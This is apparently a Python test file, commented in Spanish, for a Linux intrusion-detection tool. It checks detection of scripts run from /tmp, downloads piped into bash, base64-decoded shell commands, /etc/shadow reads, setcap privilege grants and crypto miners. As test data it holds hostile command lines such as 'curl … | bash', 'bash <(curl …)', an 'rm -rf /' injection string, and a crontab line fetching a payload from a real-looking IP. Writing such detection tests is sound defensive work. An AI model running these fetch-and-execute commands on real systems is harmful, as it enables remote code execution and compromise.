"""W12: un servicio que ejecuta un script desde un sitio escribible (`sh /tmp/x.sh`).

El gate niega a un servicio EJECUTAR un fichero de /tmp; leerlo con un intérprete es un exec de /bin/sh, el rodeo de
siempre. Medido con Atomic Red Team (T1059.004 «New script file in the tmp directory»): no lo veía nadie."""
import os
import shutil

os.environ["ARX_LANG"] = "es"

import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from arx.modules import attack, execwatch, procring, profile, response  # noqa: E402
import _fakeproc  # noqa: E402  (pids inventados: su /proc, simulado)

NOW = datetime(2026, 12, 8, 12, 0, tzinfo=timezone.utc)


def ev(argv, exe=None, unit="system.slice/run-u42.service", **kw):
    exe = exe or f"/usr/bin/{argv[0]}"
    return {"pid": 999999, "start": 1, "exe": exe, "argv": argv, "unit": unit, "user": "root", "ppid": 1,
            "parent_exe": "/usr/lib/systemd/systemd", **kw}


@_fakeproc.isolated
class WritableScript(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)

    def test_un_script_de_tmp(self):
        self.assertEqual(execwatch.writable_script(ev(["bash", "/tmp/tmp.Xa1"])), "/tmp/tmp.Xa1")
        self.assertEqual(execwatch.writable_script(ev(["sh", "-e", "/dev/shm/.x"], exe="/usr/bin/dash")), "/dev/shm/.x")
        self.assertEqual(execwatch.writable_script(ev(["python3", "-u", "/var/tmp/a.py"], exe="/usr/bin/python3.12")),
                         "/var/tmp/a.py")
        self.assertEqual(execwatch.writable_script(ev(["perl", "/tmp/../tmp/p.pl"], exe="/usr/bin/perl5.36")),
                         "/tmp/p.pl")

    def test_el_codigo_en_linea_no_es_un_script(self):
        for argv, exe in ((["bash", "-c", "/tmp/x"], None), (["bash", "-ec", "true"], None),
                          (["sh", "-xc", "true"], "/usr/bin/dash"), (["python3", "-m", "http.server"], None),
                          (["python3", "-c", "print(1)"], None), (["perl", "-pe", "s/a/b/", "/tmp/f"], None),
                          (["php", "-r", "echo 1;"], "/usr/bin/php8.3"), (["node", "--eval", "1"], None),
                          (["ruby", "-e", "p 1"], None)):
            self.assertIsNone(execwatch.writable_script(ev(argv, exe=exe)), argv)

    def test_fuera_de_un_sitio_escribible_o_sin_interprete(self):
        self.assertIsNone(execwatch.writable_script(ev(["bash", "/usr/local/bin/backup.sh"])))
        self.assertIsNone(execwatch.writable_script(ev(["cat", "/tmp/x"])))
        self.assertIsNone(execwatch.writable_script(ev(["bash"])))
        self.assertIsNone(execwatch.writable_script(ev(["bash", "--login"])))

    def test_las_opciones_que_llevan_argumento_no_esconden_el_script(self):
        """Revisión de la fase 7: `bash -O extglob /tmp/x.sh` tomaba «extglob» por el script, y `perl -I /tmp …`
        acababa en el directorio. `php -f` nombra el script; `--` corta las opciones."""
        cases = ((["bash", "-O", "extglob", "/tmp/x.sh"], None, "/tmp/x.sh"),
                 (["bash", "--rcfile", "/etc/bash.bashrc", "/tmp/x.sh"], None, "/tmp/x.sh"),
                 (["python3", "-W", "ignore", "/tmp/x.py"], "/usr/bin/python3", "/tmp/x.py"),
                 (["python3", "-X", "dev", "-u", "/var/tmp/y.py"], "/usr/bin/python3", "/var/tmp/y.py"),
                 (["perl", "-I", "/tmp/lib", "/tmp/x.pl"], "/usr/bin/perl", "/tmp/x.pl"),
                 (["php", "-d", "x=1", "-f", "/tmp/w.php"], "/usr/bin/php8.3", "/tmp/w.php"),
                 (["ruby", "-r", "json", "/tmp/r.rb"], "/usr/bin/ruby3.2", "/tmp/r.rb"),
                 (["bash", "--", "/tmp/z.sh"], None, "/tmp/z.sh"))
        for argv, exe, want in cases:
            self.assertEqual(execwatch.writable_script(ev(argv, exe=exe)), want, argv)

    def test_con_el_programa_por_su_entrada_lo_demas_son_argumentos(self):
        """`python3 - /var/tmp/datos.json` y `bash -s /tmp/lista` no ejecutan ese fichero: lo reciben."""
        for argv in (["python3", "-", "/var/tmp/x/incidents.jsonl"], ["python3", "-u", "-", "/tmp/a"],
                     ["python3", "-W", "ignore", "-", "/tmp/a"], ["perl", "-", "/tmp/a"], ["ruby", "-", "/tmp/a"],
                     ["node", "-", "/tmp/a"], ["php", "--", "/tmp/a"], ["bash", "-s", "/tmp/a"],
                     ["sh", "-s", "--", "/tmp/a"], ["bash", "-es", "/tmp/a"], ["bash", "-so", "posix", "/tmp/a"],
                     ["zsh", "-s", "/tmp/a"]):
            self.assertIsNone(execwatch.writable_script(ev(argv)), argv)

    def test_las_formas_de_una_shell_de_nombrar_su_script(self):
        for argv in (["bash", "-", "/tmp/x.sh"], ["dash", "-", "/tmp/x.sh"], ["bash", "-eo", "pipefail", "/tmp/x.sh"],
                     ["bash", "-euo", "pipefail", "/tmp/x.sh"], ["bash", "-posix", "/tmp/x.sh"],
                     ["bash", "-norc", "/tmp/x.sh"], ["bash", "--posix", "--norc", "/tmp/x.sh"],
                     ["bash", "-rcfile", "/etc/bash.bashrc", "/tmp/x.sh"], ["bash", "--rcfile=/etc/x", "/tmp/x.sh"],
                     ["bash", "-o", "errexit", "+O", "extglob", "/tmp/x.sh"], ["python3", "-bs", "/tmp/x.sh"]):
            self.assertEqual(execwatch.writable_script(ev(argv)), "/tmp/x.sh", argv)
        for argv in (["bash", "-s", "-c", "true", "/tmp/a"], ["sh", "--command", "x", "/tmp/a"]):
            self.assertIsNone(execwatch.writable_script(ev(argv)), argv)

    def test_una_sustitucion_de_procesos_con_una_descarga(self):
        got = execwatch.writable_script(ev(["bash", "/dev/fd/63"],
                                           parent_title="sh -c bash <(curl -s https://x.example/i.sh)"))
        self.assertTrue(got and got.startswith("| "))
        self.assertIsNone(execwatch.writable_script(ev(["bash", "/dev/fd/63"], parent_title="sh -c bash <(echo id)")))

    def test_los_scriptlets_de_un_gestor_de_paquetes_no(self):
        with mock.patch.object(procring, "package_manager", lambda pid: pid == 4242):
            self.assertIsNone(execwatch.writable_script(ev(["sh", "/var/tmp/rpm-tmp.Ab12", "1"], exe="/usr/bin/bash",
                                                            ppid=4242)))
            self.assertEqual(execwatch.writable_script(ev(["sh", "/var/tmp/rpm-tmp.Ab12", "1"], exe="/usr/bin/bash",
                                                          ppid=7)), "/var/tmp/rpm-tmp.Ab12")


@_fakeproc.isolated
class FreshScript(unittest.TestCase):
    """B101 (ATT&CK, «Linux Download File and Run»): `curl -sO …/atomic.sh; bash atomic.sh` desde un
    servicio, fuera de /tmp, no se veía. Un script recién escrito que ningún paquete instaló se juzga igual."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(__import__("shutil").rmtree, self.d, True)
        for target, name, value in ((procring, "package_manager", lambda pid: False),
                                    (execwatch.os.path, "realpath", lambda p: p)):
            p = mock.patch.object(target, name, value)
            p.start()
            self.addCleanup(p.stop)

    def script(self, age=10):
        path = os.path.join(self.d, "atomic.sh")
        with open(path, "w") as f:
            f.write("echo hi\n")
        t = __import__("time").time() - age
        os.utime(path, (t, t))
        return path

    def test_a_fresh_script_from_no_package(self):
        path = self.script()
        from arx.modules import pkgdb
        with mock.patch.object(pkgdb, "owner", lambda p: None):
            self.assertIsNotNone(execwatch.fresh_unowned_script(path))
            e = ev(["bash", path])
            with mock.patch.object(execwatch, "fresh_unowned_script", lambda p, root="": 12), \
                    mock.patch.object(execwatch, "_in_writable_zone", lambda p: False):   # en Linux, mkdtemp es /tmp
                self.assertEqual(execwatch.writable_script(e), path)
            self.assertEqual(e["script_fresh"], 12)
            e["script"] = path
            f = profile._exec_finding(e, "tmp_script")
            self.assertEqual(f["sev"], "high")
            self.assertIn("sin paquete que lo instalara", f["detail"])

    def test_old_or_packaged_scripts_are_not(self):
        from arx.modules import pkgdb
        old = self.script(age=3600)
        # el ctime no se puede retrasar (por eso cuenta: un atacante sí puede retrasar el mtime); se simula uno antiguo
        t = __import__("time").time() - 3600
        with mock.patch.object(pkgdb, "owner", lambda p: None), \
                mock.patch.object(execwatch.os, "stat", lambda p: mock.Mock(st_mtime=t, st_ctime=t)):
            self.assertIsNone(execwatch.fresh_unowned_script(old))
        new = self.script()
        with mock.patch.object(pkgdb, "owner", lambda p: "puppet-agent"):
            self.assertIsNone(execwatch.fresh_unowned_script(new))

        def busy(p):
            raise pkgdb.NoAnswer("dpkg ocupado")
        with mock.patch.object(pkgdb, "owner", busy):
            self.assertIsNone(execwatch.fresh_unowned_script(new))   # sin respuesta, no se acusa


class Learned(unittest.TestCase):
    def subject(self, status="watching", until=NOW - timedelta(days=1), unit="chef-client.service"):
        return {"unit": unit, "status": status, "exec_until": until.isoformat(), "execs": []}

    def test_sin_perfil_o_de_un_solo_uso_no_sabe_nada(self):
        e = ev(["bash", "/tmp/x"])
        self.assertFalse(profile._writable_script_known(None, e, NOW, {}))
        self.assertFalse(profile._writable_script_known(self.subject(unit="run-u42.service"), e, NOW, {}))
        # systemd 257 (Debian 13) las llama de otra forma
        e2 = ev(["bash", "/tmp/x"], unit="system.slice/run-p104622-i104922.service")
        self.assertFalse(profile._writable_script_known(self.subject(unit="run-p104622-i104922.service"), e2, NOW, {}))
        self.assertTrue(profile._TRANSIENT_RE.match("run-r9f3a.service"))
        self.assertFalse(profile._TRANSIENT_RE.match("run-parts.service"))

    def test_se_aprende_por_interprete_mientras_se_observa(self):
        s = self.subject(status="observing")
        e = ev(["bash", "/tmp/chef-script123"], unit="system.slice/chef-client.service")
        self.assertTrue(profile._writable_script_known(s, e, NOW, {}))
        self.assertEqual(s["writable_scripts"], ["bash"])
        s["status"] = "watching"
        self.assertTrue(profile._writable_script_known(s, e, NOW, {}))       # lo aprendido sigue siendo normal
        py = ev(["python3", "/tmp/x.py"], exe="/usr/bin/python3", unit="system.slice/chef-client.service")
        self.assertFalse(profile._writable_script_known(s, py, NOW, {}))     # otro intérprete, no

    def test_sshd_no_se_mira_aqui(self):
        self.assertTrue(profile._writable_script_known(
            None, ev(["sh", "-e", "/tmp/akc"], unit="system.slice/system-sshd.slice/sshd@1-2:22-3:4.service"), NOW, {}))

    def test_mantenimiento_no_se_mira_y_cron_solo_avisa(self):
        self.assertTrue(profile._writable_script_known(
            None, ev(["sh", "/tmp/x"], unit="system.slice/apt-daily-upgrade.service"), NOW, {}))
        e = ev(["sh", "/tmp/x"], unit="system.slice/cron.service")
        self.assertFalse(profile._writable_script_known(self.subject(unit="cron.service"), e, NOW, {}))
        self.assertTrue(e.get("script_alert_only"))
        f = profile._exec_finding({**e, "script": "/tmp/x"}, "tmp_script")
        self.assertEqual(f["sev"], "med")
        self.assertTrue(f["target"]["alert_only"])


class Finding(unittest.TestCase):
    def test_alto_con_el_script_y_su_tecnica(self):
        e = ev(["bash", "/tmp/tmp.Xa1"], script="/tmp/tmp.Xa1")
        f = profile._exec_finding(e, "tmp_script")
        self.assertEqual((f["kind"], f["sev"]), ("unexpected_exec", "high"))
        self.assertEqual(f["target"]["script"], "/tmp/tmp.Xa1")
        self.assertTrue(f["harm"])                                   # con daño: se congela, no solo se aísla
        self.assertIn("/tmp/tmp.Xa1", f["detail"])
        self.assertEqual(attack.technique_ids("unexpected_exec", f["target"]), ["T1059.004"])
        self.assertEqual(attack.technique_ids("unexpected_exec", {"script": "/tmp/a.py", "exe": "/usr/bin/python3"}),
                         ["T1059.006"])
        self.assertEqual(attack.technique_ids("unexpected_exec", {"exe": "/usr/bin/bash"}), [])  # sin script: nada

    def test_each_interpreter_names_its_technique(self):
        for exe, script, want in (("/usr/bin/python3.12", "/tmp/a.py", "T1059.006"), ("/usr/bin/perl", "/tmp/a.pl", "T1059")):
            f = profile._exec_finding(ev([exe, script], exe=exe, script=script), "tmp_script")
            self.assertEqual((f["kind"], attack.technique_ids(f["kind"], f["target"])), ("unexpected_exec", [want]))


class Evidence(unittest.TestCase):
    def test_copia_solo_de_un_fichero_normal_sin_seguir_enlaces(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        script, link = os.path.join(d, "x.sh"), os.path.join(d, "l.sh")
        Path(script).write_text("id\n")
        os.symlink("/etc/hostname", link)
        kept = []
        with mock.patch.object(response, "quarantine_file", lambda p, **k: kept.append((p, k)) or "/v/q-1-x.sh"):
            self.assertIn("q-1-x.sh", response._keep_script(script))
            self.assertIn("no es un fichero normal", response._keep_script(link))
            self.assertIn("ya no está", response._keep_script(os.path.join(d, "nada.sh")))
        self.assertEqual(len(kept), 1)
        self.assertEqual(kept[0][0], script)
        self.assertIs(kept[0][1]["remove"], False)                    # se copia, no se mueve
        self.assertIsInstance(kept[0][1]["fd"], int)                  # del descriptor ya abierto (sin seguir enlaces)


class EvidenceDevices(unittest.TestCase):
    def test_un_dispositivo_tras_un_directorio_enlazado_ni_se_abre(self):
        """Revisión de seguridad de la fase 7: /tmp/d/p → /dev y `sh /tmp/d/p/pts/N` hacían que root abriera un
        dispositivo (un pty sin O_NOCTTY pasaría a ser el terminal de control de Arx). Se mira con O_PATH primero."""
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        os.symlink("/dev", os.path.join(d, "p"))
        kept = []
        with mock.patch.object(response, "quarantine_file", lambda p, **k: kept.append(p) or "/v/q"):
            self.assertIn("no es un fichero normal", response._keep_script(os.path.join(d, "p", "null")))
        self.assertEqual(kept, [])


@_fakeproc.isolated
class Hot(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)
        profile._HOT.clear()
        self.addCleanup(profile._HOT.clear)

    def test_una_unidad_sin_perfil_se_congela_ya(self):
        e = ev(["bash", "/tmp/tmp.Xa1"])
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: None):
            self.assertEqual(profile.hot_verdict(e), "tmp_script")
        self.assertEqual(e["script"], "/tmp/tmp.Xa1")

    def test_mientras_aprende_no_y_lo_aprendido_tampoco(self):
        e = ev(["bash", "/tmp/chef1"], unit="system.slice/chef-client.service")
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: {"status": "observing"}):
            self.assertIsNone(profile.hot_verdict(e))
        profile._HOT["system.slice/chef-client.service"] = {"unit": "chef-client.service",
                                                             "writable_scripts": ["bash"], "execs": []}
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: None):
            self.assertIsNone(profile.hot_verdict(e))

    def test_cron_mantenimiento_y_sshd_nunca_se_congelan(self):
        """sshd tiene su propia regla (lo que declara su configuración, antes de autenticar): un AuthorizedKeysCommand
        que es un script en /tmp lo decide ella (test_core_exec, sshd-config-lab)."""
        for unit in ("system.slice/unattended-upgrades.service",
                     "system.slice/system-sshd.slice/sshd@1-2:22-3:4.service", "system.slice/ssh.service"):
            with mock.patch.object(profile, "_hot_subject_now", lambda u: None):
                self.assertIsNone(profile.hot_verdict(ev(["sh", "/tmp/x"], unit=unit)), unit)


if __name__ == "__main__":
    unittest.main()


@_fakeproc.isolated
class OneOffUnitSecrets(unittest.TestCase):
    """Atomic Red Team T1003.008 («Access /etc/shadow»), como un servicio: una unidad de systemd-run no tiene perfil
    (nada aprendido) y su lectura de shadow se descartaba."""

    def test_una_unidad_de_un_solo_uso_que_lee_shadow_avisa(self):
        from arx.modules import filewatch
        evs = [{"unit": "system.slice/run-u42.service", "file": "/etc/shadow", "pid": 77, "start": 5,
                "exe": "/usr/bin/cat"},
               {"unit": "system.slice/run-u42.service", "file": "/etc/shadow", "pid": 78, "start": 6,
                "exe": "/usr/bin/cat"},
               {"unit": "system.slice/cron.service", "file": "/etc/shadow", "pid": 79, "start": 7,
                "exe": "/usr/sbin/cron"}]
        with mock.patch.object(filewatch, "drain", lambda: list(evs)):
            got = profile._read_events({}, NOW, {})
        self.assertEqual([(f["kind"], f["sev"], f["target"]["unit"]) for f in got],
                         [("sensitive_read", "high", "run-u42.service")])     # una vez; cron, no
        self.assertIn("systemd-run", got[0]["detail"])


@_fakeproc.isolated
class Piped(unittest.TestCase):
    """Atomic Red Team T1059.004 «Command-Line Interface» (`curl … | bash`) y «Obfuscated command line scripts»
    (`echo … | base64 -d | /bin/bash`): el intérprete lee su entrada; la línea de su padre lo delata."""

    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)

    def test_una_descarga_o_lo_decodificado_por_una_tuberia(self):
        for title in ("sh -c curl -sS https://x.example/echo-art-fish.sh | bash",
                      "/bin/sh -c wget --quiet -O - https://x.example/a.sh | sudo bash -s",
                      "sh -c echo -n aWQ= | base64 -d |/bin/bash",
                      "bash -c curl -fsSL http://203.0.113.9/k.py | python3"):
            exe = "/usr/bin/python3" if title.endswith("python3") else "/usr/bin/bash"
            got = execwatch.writable_script(ev([os.path.basename(exe)], exe=exe, parent_title=title))
            self.assertTrue(got and got.startswith("| "), title)

    def test_lo_que_no_es_eso(self):
        for title in ("sh -c curl -s https://x.example/health > /dev/null; bash /usr/local/bin/ok.sh",
                      "sh -c echo hola | bash", "sh -c cat /etc/motd | bash", ""):
            self.assertIsNone(execwatch.writable_script(ev(["bash"], parent_title=title)), title)
        self.assertIsNone(execwatch.writable_script(ev(["bash", "-c", "id"],
                                                       parent_title="sh -c curl x | bash -c id")))

    def test_se_aprende_aparte_y_el_hallazgo_lo_dice(self):
        e = ev(["bash"], unit="system.slice/agent.service", script="| sh -c curl https://x | bash")
        self.assertEqual(profile._script_key(e), "|bash")
        s = {"unit": "agent.service", "status": "watching", "exec_until": (NOW - timedelta(days=1)).isoformat(),
             "execs": [], "writable_scripts": ["bash"]}
        self.assertFalse(profile._writable_script_known(s, e, NOW, {}))   # /tmp aprendido no vale para la tubería
        f = profile._exec_finding(e, "tmp_script")
        self.assertEqual(f["sev"], "high")
        self.assertIn("curl https://x | bash", f["detail"])
        self.assertEqual(attack.technique_ids("unexpected_exec", f["target"]), ["T1059.004"])


class SetcapFromAService(unittest.TestCase):
    """Atomic Red Team T1548.001 «Provide the SetUID capability to a file»: `setcap cap_setuid=ep /tmp/evilBinary`.
    El recorrido de cada hora solo veía los directorios de binarios; ahora también las zonas escribibles, y lo que pone
    `setcap` lanzado por un servicio se mira en el barrido."""

    def setUp(self):
        profile._CAPS_PENDING.clear()
        self.addCleanup(profile._CAPS_PENDING.clear)

    def test_el_recorrido_mira_las_zonas_escribibles(self):
        from arx.modules import recon
        for d in ("/tmp", "/var/tmp", "/dev/shm"):
            self.assertIn(d, recon.CAP_DIRS)

    def test_setcap_de_un_servicio_se_mira_al_terminar(self):
        from arx.modules import baseline, recon
        e = ev(["setcap", "cap_setuid=ep", "/tmp/evilBinary"], exe="/usr/sbin/setcap")
        self.assertEqual(profile._setcap_targets(e), [os.path.realpath("/tmp") + "/evilBinary"])  # macOS: /private/tmp
        self.assertEqual(profile._setcap_targets(ev(["bash", "/tmp/x"])), [])
        profile._CAPS_PENDING.append(("/tmp/evilBinary", 50, 1, "/usr/sbin/setcap", "system.slice/run-u7.service"))
        alive = {"v": True}
        with mock.patch.object(execwatch, "same_process", lambda pid, exe, start: alive["v"]), \
                mock.patch.object(recon, "caps_of", lambda p: "cap_setuid"), \
                mock.patch.object(baseline, "load", lambda: {"sets": {"file_caps": ["/usr/bin/ping|cap_net_raw"]}}):
            self.assertEqual(profile._caps_findings(), [])               # setcap aún corre: espera
            self.assertEqual(len(profile._CAPS_PENDING), 1)
            alive["v"] = False
            got = profile._caps_findings()
        self.assertEqual([(f["kind"], f["sev"], f["fp_key"]) for f in got],
                         [("file_caps_new", "crit", "file_caps_new|/tmp/evilBinary|cap_setuid")])   # la del recorrido
        self.assertIn("run-u7.service", got[0]["detail"])
        self.assertEqual(profile._CAPS_PENDING, [])

    def test_lo_que_la_base_conoce_o_sin_capacidades_no(self):
        from arx.modules import baseline, recon
        profile._CAPS_PENDING.append(("/usr/bin/ping", 50, 1, "/usr/sbin/setcap", "system.slice/x.service"))
        profile._CAPS_PENDING.append(("/tmp/none", 51, 1, "/usr/sbin/setcap", "system.slice/x.service"))
        with mock.patch.object(execwatch, "same_process", lambda *a: False), \
                mock.patch.object(recon, "caps_of", lambda p: "cap_net_raw" if p == "/usr/bin/ping" else None), \
                mock.patch.object(baseline, "load", lambda: {"sets": {"file_caps": ["/usr/bin/ping|cap_net_raw"]}}):
            self.assertEqual(profile._caps_findings(), [])


@_fakeproc.isolated
class ReviewPhase7(unittest.TestCase):
    """/code-review de la fase 7."""

    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)
        profile._HOT.clear()
        self.addCleanup(profile._HOT.clear)
        self.state = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.state, True)
        e = mock.patch.dict(os.environ, {"ARX_STATE_DIR": self.state, "ARX_CONFIG_DIR": self.state})
        e.start()
        self.addCleanup(e.stop)

    def test_aceptar_un_script_se_guarda_aparte_y_vale(self):
        """Aceptar iba a `execs` (bash pasaba a ser normal para todo) y el script seguía congelándose."""
        e = ev(["bash", "/tmp/chef-1.sh"], unit="system.slice/chef-client.service", script="/tmp/chef-1.sh")
        f = profile._exec_finding(e, "tmp_script")
        self.assertEqual((f["set"], f["item"]), ("writable_script", "system.slice/chef-client.service|bash"))
        self.assertEqual(f["fp_key"], "writable_script|system.slice/chef-client.service|bash")
        self.assertTrue(profile.accept_writable_script(f["item"]))
        self.assertIn("bash", profile._accepted_scripts("system.slice/chef-client.service"))
        s = {"unit": "chef-client.service", "status": "watching",
             "exec_until": (NOW - timedelta(days=1)).isoformat(), "execs": []}
        self.assertTrue(profile._writable_script_known(s, dict(e), NOW, {}))
        self.assertEqual(s["execs"], [])                                       # bash no es normal para todo
        with mock.patch.object(profile, "_hot_subject_now", lambda u: s):
            profile._HOT["system.slice/chef-client.service"] = s
            self.assertIsNone(profile.hot_verdict(ev(["bash", "/tmp/chef-2.sh"],
                                                     unit="system.slice/chef-client.service")))
        self.assertFalse(profile.accept_writable_script("system.slice/x.service|bash; rm -rf /"))

    def test_una_instancia_de_plantilla_se_acepta_por_su_plantilla(self):
        unit = "system.slice/system-postgresql.slice/postgresql@15-main.service"
        e = ev(["sh", "/tmp/pg.sh"], unit=unit, exe="/usr/bin/dash")
        with mock.patch.object(profile, "_hot_subject_now", lambda u: None):
            self.assertEqual(profile.hot_verdict(dict(e)), "tmp_script")          # nunca tendrá perfil
            self.assertTrue(profile.accept_writable_script(f"{unit}|dash"))
            other = "system.slice/system-postgresql.slice/postgresql@16-main.service"
            self.assertIsNone(profile.hot_verdict(ev(["sh", "/tmp/pg.sh"], unit=other, exe="/usr/bin/dash")))

    def test_un_servicio_recien_arrancado_lo_decide_el_barrido(self):
        """Sin perfil todavía, pero el barrido se lo hará (y aprenderá): no se congela en caliente."""
        with mock.patch.object(profile, "_hot_subject_now", lambda u: None):
            self.assertIsNone(profile.hot_verdict(ev(["sh", "/tmp/setup.sh"], unit="system.slice/newapp.service")))

    def test_dnf_en_una_unidad_de_un_solo_uso_no_es_un_robo_de_shadow(self):
        from arx.modules import filewatch
        evs = [{"unit": "system.slice/run-r9f3a.service", "file": "/etc/shadow", "pid": 77, "start": 5,
                "exe": "/usr/sbin/useradd"}]
        with mock.patch.object(filewatch, "drain", lambda: list(evs)), \
                mock.patch.object(profile, "_package_transaction", lambda pid, unit: True):
            self.assertEqual(profile._read_events({}, NOW, {}), [])

    def test_setcap_usa_la_ruta_real_y_no_mira_los_paquetes(self):
        e = ev(["setcap", "cap_net_raw+ep", "/bin/ping"], exe="/usr/sbin/setcap", ppid=4)
        with mock.patch.object(profile, "_package_transaction", lambda pid, unit: False), \
                mock.patch.object(profile.os.path, "realpath", lambda p: "/usr/bin" if p == "/bin" else p):
            self.assertEqual(profile._setcap_targets(e), ["/usr/bin/ping"])
        with mock.patch.object(profile, "_package_transaction", lambda pid, unit: True):
            self.assertEqual(profile._setcap_targets(e), [])


class UrgentExec(unittest.TestCase):
    """execution-lab (Ubuntu 24.04): un programa desde memoria se vio a los 18 s y un minero a los 30 s, esperando al
    barrido. Su exec en un servicio lo adelanta."""

    def test_memoria_y_mineros_si_lo_demas_no(self):
        self.assertTrue(execwatch.urgent_exec({"exe": "/memfd:x", "argv": ["x"]}))
        self.assertFalse(execwatch.urgent_exec({"exe": "/memfd:runc_cloned:runc", "argv": ["runc"]}))
        self.assertTrue(execwatch.urgent_exec({"exe": "/usr/local/bin/xmrig", "argv": ["xmrig"]}))
        self.assertTrue(execwatch.urgent_exec({"exe": "/usr/bin/python3",
                                               "argv": ["python3", "-c", "x", "-o", "stratum+tcp://p:3333"]}))
        self.assertFalse(execwatch.urgent_exec({"exe": "/usr/bin/sleep", "argv": ["sleep", "5"]}))


@_fakeproc.isolated
class CronPipedDownload(unittest.TestCase):
    """Servidor de pruebas: el bot dejó en el crontab de la cuenta asaltada `curl -s <IP>/.x/black3 | bash`."""

    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)

    def test_cron_piping_a_download_into_bash_is_high_and_frozen_a_script_in_tmp_only_alerts(self):
        piped = ev(["bash"], unit="system.slice/cron.service",
                   parent_title="/bin/sh -c curl -s 195.24.237.240/.x/black3 | bash >/dev/null 2>&1")
        with mock.patch.object(profile, "_hot_subject_now", lambda u: None), \
                mock.patch.object(profile, "_accepted_scripts", lambda unit, st=None: set()):
            self.assertEqual(profile.hot_verdict(piped), "tmp_script")
            plain = ev(["sh", "/tmp/x.sh"], unit="system.slice/cron.service")
            self.assertIsNone(profile.hot_verdict(plain))
            s = {"unit": "cron.service", "status": "watching", "exec_until": (NOW - timedelta(days=1)).isoformat(),
                 "execs": []}
            e = dict(piped)
            self.assertFalse(profile._writable_script_known(s, e, NOW, {}))
            self.assertFalse(e.get("script_alert_only"))
            self.assertEqual(profile._exec_finding(e, "tmp_script")["sev"], "high")
